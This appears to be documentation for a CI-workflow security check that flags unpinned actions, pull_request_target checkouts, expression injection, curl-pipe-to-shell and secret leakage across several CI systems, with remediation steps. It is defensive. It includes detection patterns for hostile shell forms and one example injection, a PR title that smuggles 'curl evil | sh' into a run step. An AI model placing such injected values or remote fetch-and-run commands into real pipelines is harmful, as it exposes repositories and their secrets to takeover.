# ci-security – Risky CI workflow settings

**Category:** Security · **Severity:** MEDIUM (some findings HIGH) · **Automatic fix:** pinning actions only

## What the check looks for

Reads `.github/workflows/*.yml`, `.forgejo/workflows/*.yml`, `.gitea/workflows/*.yml`, `.gitlab-ci.yml`, `.woodpecker.yml` / `.woodpecker/` and `.drone.yml` (read only via `yaml.safe_load`, nothing is executed or downloaded).

If you are on a branch other than the default one, it also reads the GitHub Actions, Forgejo and Gitea workflows from the default branch (preferably from the remote, e.g. `origin/main`) that differ from the working tree: the `pull_request_target`, `workflow_run`, `issue_comment` and `schedule` events run the workflow as it is on the default branch, so the risk applies there even if your branch has already fixed it. Such a finding starts with “on the default branch main:” and no automatic fix is offered for it. Files are read from git (`git ls-tree`, `git cat-file`), nothing is checked out.

GitHub Actions, Forgejo and Gitea:

- **Action not pinned to a commit SHA** – `uses: owner/action@v4` instead of `@<40 hex>`. Severity depends on who owns the action and what the ref points to:

  | | version tag (`@v4`, `@v1.2.3`, `@v2.0.0-rc.1`, short SHA) | branch (`@master`, `@main`, `@stable`, anything that is not a version) |
  |---|---|---|
  | GitHub (`actions/…`, `github/…`) | low | medium |
  | third party | medium; **high** in a workflow that uses secrets | medium; **high** in a workflow that uses secrets |

  A branch changes with every push to the action's repo, with no release and no way to tell afterwards which code ran – so it is more serious than a tag. High is reserved for foreign code that gets secrets (or `secrets: inherit` for a called workflow); a third-party branch without secrets (e.g. the recommended `dtolnay/rust-toolchain@master`) is medium like a tag. The branch is marked by the message ("master is a branch, not a version"), by the order (branches come first among a workflow's unpinned actions) and by the finding data: `owner` (`first-party` / `third-party`) and `ref_type` (`version` / `branch`). The finding key does not change with the severity, so allowlist entries keep matching. Local actions (`./…`) and owners listed in `[ci] trusted_action_owners` are not reported.
- **Called (reusable) workflow not pinned to a SHA** – `jobs.<id>.uses: owner/repo/.github/workflows/x.yml@v1`. Same rules as actions; **high** when the job passes secrets to it (`secrets: inherit`).
- **`pull_request_target` checking out PR code** (`ref: ${{ github.event.pull_request.head.sha }}`) – high. The same for `issue_comment`: there the PR head is looked up in another step, so a checkout with any expression in `ref:` (`${{ steps.pr.outputs.head_sha }}`), `refs/pull/…` or `gh pr checkout` is enough.
- **Expression injection into `run:`** from fields controlled by the PR or issue author (`github.event.issue.title`, `…pull_request.title`, `github.head_ref`, `…comment.body` …) – high.
- **Broad token permissions** – `permissions: write-all`, or missing `permissions` in a workflow triggered by foreign PRs (`pull_request_target`, `workflow_run`, `issue_comment`) – medium.
- **Secrets printed to the log** – `echo ${{ secrets.X }}`, or `set -x` in a step that uses a secret – medium.
- **`secrets: inherit` for a called workflow from another repo** – the called workflow gets every secret of the repo – medium. Local `./.github/workflows/…` is not reported.
- **`curl … | sh` in a `run:` step** – the downloaded script runs unchecked – medium. The forms `sh -c "$(curl …)"`, `bash <(curl …)`, `curl … | python3 -` (Python only with the script from stdin, not `| python3 -c '…'` or `| python3 -m json.tool`) and a command split over several lines with a backslash count too. Quoted text after `echo`/`printf` (`echo "curl … | sh is bad"`) is not assessed; a command substitution in double quotes (`echo "$(curl … | sh)"`, `` echo "`…`" ``) is run by the shell and is assessed.
- **Untrusted input in `GITHUB_ENV`, `GITHUB_PATH` or `GITHUB_OUTPUT`** – the step writes a variable whose value is controlled by the PR or issue author (`env: BRANCH: ${{ github.head_ref }}` → `echo "B=$BRANCH" >> $GITHUB_ENV`). The variable may come from the `env:` of the step, the job or the whole workflow; writes through `>>`, `| tee -a "$GITHUB_ENV"`, a block `{ …; } >> "$GITHUB_ENV"` and a heredoc (`cat >> "$GITHUB_ENV" <<EOF`) all count. High for `GITHUB_ENV`/`GITHUB_PATH` in a workflow triggered by foreign content (`pull_request_target`, `workflow_run`, `issue_comment` …), medium otherwise.
- **Checkout without `persist-credentials: false`** in a workflow that runs on foreign code (`pull_request_target`, `workflow_run`, `issue_comment` – medium) or in a job that uploads artifacts (`upload-artifact` – low). The token stays in `.git/config` and can leave with the artifact.
- **Image without a digest** in `container:`, `services:` and `uses: docker://…` – low with a tag, medium without a tag or with `:latest`. An image given by a `${{ }}` expression is not assessed.
- **`workflow_run` downloads artifacts without checking their origin** (`actions/download-artifact`, `gh run download` …) and never checks `github.event.workflow_run.head_repository` – medium.
- **`dependabot.yml` without the `github-actions` ecosystem** – Dependabot is set up but does not update the actions in workflows – low. Without Dependabot, `dependency-bot-missing` reports it.
- **`self-hosted` runner in a public repo** (GitHub) – high.

**GitLab CI** (`.gitlab-ci.yml` and files from local `include:`, wildcards included):

- **Image without a fixed tag** (`image:`, `services:` globally, in `default:` and in jobs) – medium without a tag or with `:latest`, low with a tag but no digest. Images with a variable (`$IMAGE`) are not assessed.
- **Unpinned `include:`** – `project:` without `ref:` (medium) or with `ref:` pointing to a branch or tag (low), `remote:` / URL (medium), `component:` without a version or with `@~latest` (medium). `local:` and `template:` (GitLab templates) are not reported.
- **Secrets printed to the log** – `echo $DEPLOY_TOKEN` for a variable whose name looks like a secret (`TOKEN`, `SECRET`, `PASSWORD`, `API_KEY` …); `| docker login --password-stdin` and `> file` do not count – medium.
- **`curl … | sh`** in `script:`, `before_script:` and `after_script:` (the same forms as for GitHub) – medium. The `!reference [.job, script]` tag is read as a reference and does not stop the rest of the file from being checked.
- **Variables controlled by the MR or commit author** (`CI_MERGE_REQUEST_TITLE`, `CI_MERGE_REQUEST_DESCRIPTION`, `CI_COMMIT_MESSAGE`, `CI_COMMIT_TITLE`, `CI_COMMIT_REF_NAME` …) inserted into a script without quotes – medium; in `eval` or `sh -c` even when quoted – high. Inside a bash `[[ … ]]` test (`if [[ $CI_COMMIT_BRANCH == "main" ]]`) the variable is not split into words or expanded, so quotes are not needed there and it is not reported – only when the test is in command position and contains no arithmetic (`-eq`, `-lt`…, `$((…))`), `-v`/`-R`, command substitution (`$(…)`, `` `…` ``) or extended `${…}`. A single bracket `[ $VAR = x ]`, `echo [[ $VAR ]]` or a variable after the test (`[[ … ]] && eval $VAR`) is still reported. A command substitution in double quotes starts a new command line: `"$(git log $CI_COMMIT_BRANCH)"` splits the variable into words and is reported, `"$(git log "$CI_COMMIT_BRANCH")"` is not (the same for `` "`…`" ``). Indirect `${!CI_COMMIT_BRANCH}` takes the variable's content as the name of another variable and evaluates an array index (`a[$(command)]`) as code – it is reported even in quotes, as high.

**Woodpecker** (`.woodpecker.yml`, `.woodpecker/*.yml`) and **Drone** (`.drone.yml`, also several pipelines in one file):

- **Unpinned images and plugins** in steps and services – medium without a tag or with `:latest`, low with a tag; a plugin that receives secrets (`from_secret`) is medium even with a tag.
- **`privileged: true`** – the container has full access to the runner – high.
- **`curl … | sh`** in `commands:` – medium.

**Known vulnerable or compromised action versions** (e.g. `tj-actions/changed-files@v45`) are reported by `deps-vulnerable` from OSV.dev (GitHub Actions ecosystem) – this needs the network.

Workflows and GitLab CI, Woodpecker and Drone configurations that are not valid YAML are reported as `scan-incomplete` with the list of files – the check did not see their content.

## Why it matters

An action tag (`@v4`) can be moved to different code at any time by the action's author – or by an attacker who takes over their account – and that code then runs with access to your secrets (the `tj-actions/changed-files` case, 2025). `pull_request_target` runs with the repo's permissions, so checking out code from a foreign PR hands those permissions over. A `${{ … }}` expression in `run:` is substituted into the shell before it runs – a PR titled `"; curl evil | sh #` gets executed. A self-hosted runner in a public repo lets a foreign PR run code on your machine.

## What the treatment does

1. In the fix branch it pins the actions in `uses:` to a commit SHA found through the GitHub API; the original tag stays in a comment (`# v4`).
2. An action whose SHA cannot be found (no network, unknown tag) is left as it is and the preview says so.

## What is left to you

1. Fix the other rules (token permissions, expression injection into `run:`, `pull_request_target`…) by the steps below.

## Steps

1. **Pin actions to a SHA** with the tag in a comment: `uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4`. The fix does this for you when it can resolve the SHA through the GitHub API (diff preview, commit to the fixes branch). Dependabot / Renovate then keep it up to date.
2. **`pull_request_target`:** do not check out PR code; if you need it, use `pull_request` (without secrets) and pass the result on as an artifact.
3. **Injection:** pass the value through an environment variable and quote it in the shell:

   ```yaml
   - env:
       TITLE: ${{ github.event.pull_request.title }}
     run: echo "$TITLE"
   ```

4. **Permissions:** put `permissions: contents: read` at the top of the workflow and grant jobs only what they need.
5. **Secrets in the log:** do not print them (`echo`); turn `set -x` off before working with secrets (`set +x`).
6. **Called workflows:** pin them to a SHA like actions, and instead of `secrets: inherit` pass only the secrets the called workflow needs (`secrets: { TOKEN: ${{ secrets.TOKEN }} }`).
7. **`curl | sh`:** download the script to a file, verify its checksum (`sha256sum -c`) and only then run it – or use a pinned action.
8. **`GITHUB_ENV` / `GITHUB_PATH`:** do not write values from the PR author into them. If you need them, validate them (`[[ "$BRANCH" =~ ^[A-Za-z0-9._/-]+$ ]]`) and write only validated values to `GITHUB_OUTPUT`.
9. **Add `persist-credentials: false`** to `with:` of `actions/checkout` whenever the job uploads artifacts or runs on foreign code.
10. **Images:** pin them to a digest, e.g. `image: postgres:16@sha256:…` (get the digest with `docker buildx imagetools inspect postgres:16`).
11. **`workflow_run`:** only process artifacts from your own repo (`if: github.event.workflow_run.head_repository.full_name == github.repository`) and treat their content as untrusted input.
12. **Dependabot:** add `- package-ecosystem: github-actions` with `directory: /` to `.github/dependabot.yml`.
13. **GitLab:** pin images to a digest (`image: python:3.12@sha256:…`), `include: project:` to a commit (`ref: <sha>`), components to a version (`@1.2.3`), and replace `remote:` with your own copy in the repo (`local:`). Put variables from the MR author in double quotes (`git commit -m "$CI_COMMIT_TITLE"`) and never into `eval`. Mark secrets as *Masked* in the CI/CD settings and do not print them.
14. **Woodpecker / Drone:** pin images and plugins to a digest, keep `privileged: true` only for trusted pipelines (in Woodpecker only for plugins listed in `WOODPECKER_PLUGINS_PRIVILEGED`) and do not run them for foreign PRs.
15. **Self-hosted runner:** do not use it in a public repo, or require approval for runs from forks (Settings → Actions → *Require approval for all outside collaborators*).
